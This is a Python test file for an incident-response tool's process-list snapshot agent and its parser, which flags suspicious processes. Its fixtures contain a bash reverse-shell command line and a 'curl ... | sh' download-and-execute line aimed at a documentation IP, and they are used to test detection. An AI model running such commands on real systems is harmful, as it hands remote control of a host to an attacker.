"""Process-list snapshot: the agent's procfs reader on a FAKE /proc tree (files and symlinks written by the test), the profile/path rules, and
the engine parser's derived flags. The live-system run is in tests/api/test_api_endpoints.py."""
import importlib.util
import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path[:0] = [str(ROOT / "packages" / "core")]
from argus_core import fleet as F  # noqa: E402
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import proclist as PL  # noqa: E402
from argus_core.errors import ValidationError  # noqa: E402

spec = importlib.util.spec_from_file_location("argus_endpoint_pl", ROOT / "apps" / "endpoint-agent" / "argus_endpoint.py")
A = importlib.util.module_from_spec(spec)
spec.loader.exec_module(A)


def fake_proc(procs, btime=1700000000):
    d = Path(tempfile.mkdtemp(prefix="fakeproc-"))
    (d / "stat").write_text(f"cpu  1 2 3\nbtime {btime}\n")
    for pid, (comm, ppid, uid, argv, exe, start_ticks) in procs.items():
        p = d / str(pid)
        p.mkdir()
        rest = ["S", str(ppid)] + ["0"] * 17 + [str(start_ticks)] + ["0"] * 10
        (p / "stat").write_text(f"{pid} ({comm}) " + " ".join(rest) + "\n")
        (p / "status").write_text(f"Name:\t{comm}\nUid:\t{uid}\t{uid}\t{uid}\t{uid}\nThreads:\t1\n")
        (p / "cmdline").write_bytes(b"\0".join(a.encode() for a in argv) + (b"\0" if argv else b""))
        (p / "environ").write_bytes(b"AWS_SECRET_ACCESS_KEY=never-read\0")
        if exe:
            os.symlink(exe, p / "exe")
        os.symlink("/", p / "cwd")
    return str(d)


TICK = os.sysconf("SC_CLK_TCK")


class AgentSnapshot(unittest.TestCase):
    def test_procfs_record_and_environment_never_read(self):
        d = fake_proc({1: ("systemd", 0, 0, ["/sbin/init"], "/usr/lib/systemd/systemd", 1),
                       812: ("nginx", 1, 33, ["nginx: worker process"], "/usr/sbin/nginx", 100 * TICK),
                       900: ("sh", 812, 33, ["sh", "-c", "bash -i >& /dev/tcp/198.51.100.4/443 0>&1"], "/usr/bin/dash", 3600 * TICK),
                       901: ("kworker", 900, 33, ["[kworker/0:2]"], "/dev/shm/.k (deleted)", 3601 * TICK),
                       950: ("x", 1, 1000, [], None, 0)})
        s = A.process_list(d)
        self.assertEqual(list(s)[0], "format")
        self.assertEqual(s["boot_time"], "2023-11-14T22:13:20Z")
        by = {p["pid"]: p for p in s["processes"]}
        self.assertEqual((by[900]["ppid"], by[900]["uid"], by[900]["name"]), (812, 33, "sh"))
        self.assertEqual(by[900]["start_time"], "2023-11-14T23:13:20Z")
        self.assertEqual(by[901]["exe"], "/dev/shm/.k (deleted)")
        self.assertIsNone(by[950]["exe"])
        self.assertTrue(by[950]["exe_error"])                                    # unreadable is recorded with a reason, not filled in
        self.assertNotIn("never-read", json.dumps(s))

    def test_real_proc_of_this_host_round_trips_through_the_engine_parser(self):
        """REAL: this container's /proc, read by the agent and parsed by the engine."""
        s = A.process_list()
        p = PL.parse(json.dumps(s))
        self.assertEqual(p["malformed"], 0)
        self.assertIn(os.getpid(), {e["pid"] for e in p["entries"]})
        me = next(e for e in p["entries"] if e["pid"] == os.getpid())
        self.assertEqual(me["ppid"], os.getppid())
        self.assertTrue(me["start_time"].endswith("Z"))

    def test_snapshot_refused_under_root_and_off_linux(self):
        with self.assertRaises(A.AgentError):
            A.take_snapshot("process_list", "/mnt/image", tempfile.mkdtemp(), 1 << 20)
        with self.assertRaises(A.AgentError):
            A.take_snapshot("shell", None, tempfile.mkdtemp(), 1 << 20)


class Profile(unittest.TestCase):
    base = {"id": "p_snap", "version": "1", "title": "t", "platform": "linux", "description": "d", "requires_approval": True, "max_files": 1,
            "max_file_bytes": 100, "max_total_bytes": 100, "items": [], "snapshots": ["process_list"]}

    def test_snapshot_rules(self):
        p = F.validate_profile(dict(self.base), "t")
        self.assertTrue(F.path_allowed(p, "snapshot:process_list.json"))
        for bad in ("snapshot:process_list", "snapshot:shell.json", "snapshot:process_list.json/../x", "/proc/1/environ"):
            self.assertFalse(F.path_allowed(p, bad), bad)
        for over in ({"snapshots": ["shell"]}, {"snapshots": ["process_list", "process_list"]}, {"platform": "windows"}, {"snapshots": []}, {"snapshots": "process_list"}):
            with self.assertRaises(ValidationError, msg=over):
                F.validate_profile({**self.base, **over}, "t")
        cat = F.load_catalog()
        self.assertTrue(cat["linux_process_list"]["profile"]["requires_approval"])
        self.assertFalse(any(F.path_allowed(e["profile"], "snapshot:process_list.json") for k, e in cat.items() if k != "linux_process_list"))


def snap(procs, **top):
    return json.dumps({"format": "argus.process_list/1", "host": "web1", "taken_at": "2026-12-01T10:00:00Z", "boot_time": "2026-11-30T00:00:00Z",
                       "euid": 0, "truncated": False, "processes_seen": len(procs), "errors": [], "processes": procs, **top})


def proc(pid, ppid, name, argv, exe, start="2026-12-01T09:00:00Z", uid=33):
    return {"pid": pid, "ppid": ppid, "uid": uid, "name": name, "state": "S", "start_time": start, "exe": exe, "exe_error": None, "cwd": "/",
            "cmdline": argv, "cmdline_truncated": False}


class Parser(unittest.TestCase):
    def test_flags_and_redaction(self):
        t = snap([proc(1, 0, "systemd", ["/sbin/init"], "/usr/lib/systemd/systemd", uid=0),
                  proc(2, 0, "kthreadd", [], None, uid=0),
                  proc(3, 2, "kworker/0:1", ["[kworker/0:1]"], None, uid=0),
                  proc(812, 1, "nginx", ["nginx: worker"], "/usr/sbin/nginx"),
                  proc(900, 812, "sh", ["sh", "-c", "curl http://198.51.100.4/x | sh"], "/usr/bin/dash"),
                  proc(901, 900, "kworker", ["[kworker/0:2]"], "/dev/shm/.k (deleted)"),
                  proc(902, 1, "x", ["./x"], "/memfd:payload (deleted)"),
                  proc(903, 1, "mysql", ["mysql", "--password=hunter2", "-h", "db"], "/usr/bin/mysql")])
        self.assertEqual(classify_head(t.encode()[:2048], len(t))["evidence_type"], "process_list")
        p = PL.parse(t)
        by = {e["pid"]: e for e in p["entries"]}
        self.assertTrue(by[900]["shell_under_service"])
        self.assertEqual(by[900]["classes"], ["download_and_execute"])
        self.assertEqual(by[900]["ips"], ["198.51.100.4"])
        self.assertTrue(by[901]["kthread_mimic"] and by[901]["deleted_exe"] and by[901]["writable_exe"])
        self.assertFalse(by[3]["kthread_mimic"])                              # a real kernel thread: parent is kthreadd
        self.assertTrue(by[902]["memfd_exe"])
        self.assertNotIn("hunter2", json.dumps(p))
        self.assertFalse(any(by[x][f] for x in (1, 812, 903) for f in ("deleted_exe", "memfd_exe", "writable_exe", "kthread_mimic", "shell_under_service")))

    def test_malformed_records_are_counted_not_repaired(self):
        p = PL.parse(snap([proc(1, 0, "a", [], None), {"pid": "x"}, "junk", proc(5, 1, "b", "not a list", "/bin/b", start="yesterday")]))
        self.assertEqual(p["malformed"], 2)
        self.assertIsNone(next(e for e in p["entries"] if e["pid"] == 5)["start_time"])
        for bad in ("{", json.dumps({"format": "other", "processes": []}), json.dumps({"format": "argus.process_list/1"})):
            with self.assertRaises(ValueError):
                PL.parse(bad)


if __name__ == "__main__":
    unittest.main()
